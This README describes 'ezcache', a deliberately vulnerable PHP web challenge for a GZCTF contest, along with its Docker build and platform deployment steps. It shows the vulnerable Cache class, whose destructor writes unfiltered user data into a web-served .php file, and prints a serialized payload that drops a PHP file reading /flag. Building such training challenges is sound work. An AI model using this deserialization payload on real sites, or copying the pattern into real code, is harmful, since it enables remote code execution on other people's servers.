# ezcache

A tiny PHP cache service used as an **easy PHP code audit** challenge: read one
class, build one serialized object, get the flag.

- **Category**: Web
- **Difficulty**: Easy
- **Flag**: dynamic, injected by GZCTF as `GZCTF_FLAG` (written to `/flag`)
- **Port**: 80

## What players get

Only the URL. The page is deliberately plain: **the full source of `index.php`
is printed at the top**, then a textarea that warms a cache entry, then the
message line and two facts (cache dir, flag path).

`lib/Cache.php` is not inlined — `index.php` `require`s it, and that path is
served back as `text/plain` (PHP execution disabled for that one file), so
players read it at `GET /lib/Cache.php`.

## The one thing to find

`src/lib/Cache.php`:

```php
class Cache
{
    public $key = 'default';
    public $value = '';

    public function __destruct()
    {
        $path = CACHE_DIR . $this->key . '.php';   // /var/www/html/cache/
        @file_put_contents($path, $this->value);
    }
}
```

Both properties are `public`, there is no filtering, and `CACHE_DIR` sits inside
the Apache docroot — so a serialized `Cache` object is an arbitrary PHP file
write, one request, no second gadget:

```php
O:5:"Cache":2:{s:3:"key";s:5:"shell";s:5:"value";s:38:"<?php echo file_get_contents('/flag');";}
```

base64 → `?data=` → `GET /cache/shell.php` → flag.

Full walkthrough: [WRITEUP.md](WRITEUP.md). Reference solver:
[exploit/solve.py](exploit/solve.py) (stdlib only, prints the flag).

## Run locally

```bash
docker compose up --build
python3 exploit/solve.py --url http://127.0.0.1:8080
```

Expected: the solver prints the contents of `/flag`
(`flag{local_test_only}` with the bundled compose file).

## Build / publish

```bash
docker build -t ezcache:latest .
docker tag ezcache:latest ghcr.io/dez-eng/ezcache:latest
docker push ghcr.io/dez-eng/ezcache:latest
```

`.github/workflows/docker.yml` does this on every push to `main` and on tags.

## GZCTF configuration

Admin → Games → *your game* → Challenges → **Add**:

| Field | Value |
| --- | --- |
| Title | `EzCache` |
| Category | `Web` |
| Type | **DynamicContainer** (per-team container + dynamic flag) |
| Image | `ghcr.io/dez-eng/ezcache:v4` (version tag — the platform reuses a cached `latest`) |
| Exposed port | `80` |
| CPU / Memory / Storage | `5` (0.5 core) / `128` MB / `64` MB |
| Flag Template | `flag{[TEAM_HASH]}` |
| Content | `deploy/challenge.md` |

GZCTF generates one flag per team from the template (`[TEAM_HASH]` →
12-hex-char team hash) and passes it as `GZCTF_FLAG`;
`docker-entrypoint.sh` writes it to `/flag` with mode `0444`.

Step-by-step + API script + pitfalls: [deploy/README.md](deploy/README.md).

## Deployment status (live)

| Field | Value |
| --- | --- |
| Platform | <http://192.168.31.246> |
| Game | `#1` 网络安全“技能比武” |
| Challenge | `#13` — `EzCache`, Web, DynamicContainer, enabled |
| Scoring | 200 fixed, difficulty 2.0, 2 hints |

Verified on the live platform (`:32818` for v3, `:32820` for v4):
`python exploit/solve.py --url http://192.168.31.246:PORT` prints the
platform-generated `flag{...}`, and `GET /lib/Cache.php` returns the gadget
source as `text/plain` (engine off for that file only). Player instances
receive one distinct flag each.

Notes from the live run:

- The GZCTF host pulls GHCR directly; `TLS handshake timeout` on
  `pkg-containers.githubusercontent.com` happens intermittently — retrying the
  same request works. Offline fallback: `docker save` / `docker load`.
- A plain-HTTP LAN registry is rejected by the platform's docker
  (`server gave HTTP response to HTTPS client`).
- `hints` in the admin API must be an array of **strings**; an array of objects
  fails the whole model with `The model field is required.`

## Layout

```
src/index.php            plain page: prints index.php source, then the unserialize entry
src/lib/Cache.php        the only class: __destruct -> file_put_contents (served as source)
apache/lib-source.conf   forces text/plain + engine off for /lib/Cache.php
Dockerfile               php:8.1-apache
docker-entrypoint.sh     GZCTF_FLAG -> /flag (0444)
exploit/solve.py         reference exploit (stdlib only)
exploit/solve.ps1        same two steps for Windows PowerShell (no curl)
deploy/                  GZCTF guide, challenge text, API helper
WP.md                    player-facing writeup
WRITEUP.md               audit + payload + fixes
```

## Links

- Repo: <https://github.com/dez-eng/ezcache>
- Image: `ghcr.io/dez-eng/ezcache:latest`
- GZCTF: <http://192.168.31.246/admin/games>